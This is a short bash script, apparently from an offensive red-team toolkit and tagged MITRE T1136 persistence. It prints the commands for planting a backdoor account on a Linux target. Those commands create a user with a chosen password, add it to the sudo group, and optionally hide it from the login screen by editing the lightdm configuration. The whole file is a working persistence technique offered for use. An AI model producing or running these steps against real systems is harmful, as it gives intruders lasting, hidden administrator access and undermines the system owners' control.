#!/usr/bin/env bash
# Script: Backdoor User
# Role: Persistence
# MITRE: T1136
# Description: Create a backdoor user (Linux)
# Usage: ./backdoor-user.sh <username> <password>

set -euo pipefail

# Colors
GREEN='\033[0;32m'
NC='\033[0m'

log_info() { echo -e "${GREEN}[INFO]${NC} $1"; }

main() {
    if [ $# -lt 2 ]; then
        echo "Usage: $0 <username> <password>"
        exit 1
    fi
    
    local user="$1"
    local pass="$2"
    
    log_info "Commands to execute on target to create backdoor user:"
    
    echo "# Create user"
    echo "sudo useradd -m -s /bin/bash $user"
    echo ""
    echo "# Set password"
    echo "echo \"$user:$pass\" | sudo chpasswd"
    echo ""
    echo "# Add to sudo group"
    echo "sudo usermod -aG sudo $user"
    echo ""
    echo "# Hide from login screen (optional - modify lightdm/gdm config)"
    echo "# echo \"HiddenUsers=$user\" >> /etc/lightdm/users.conf"
}

main "$@"
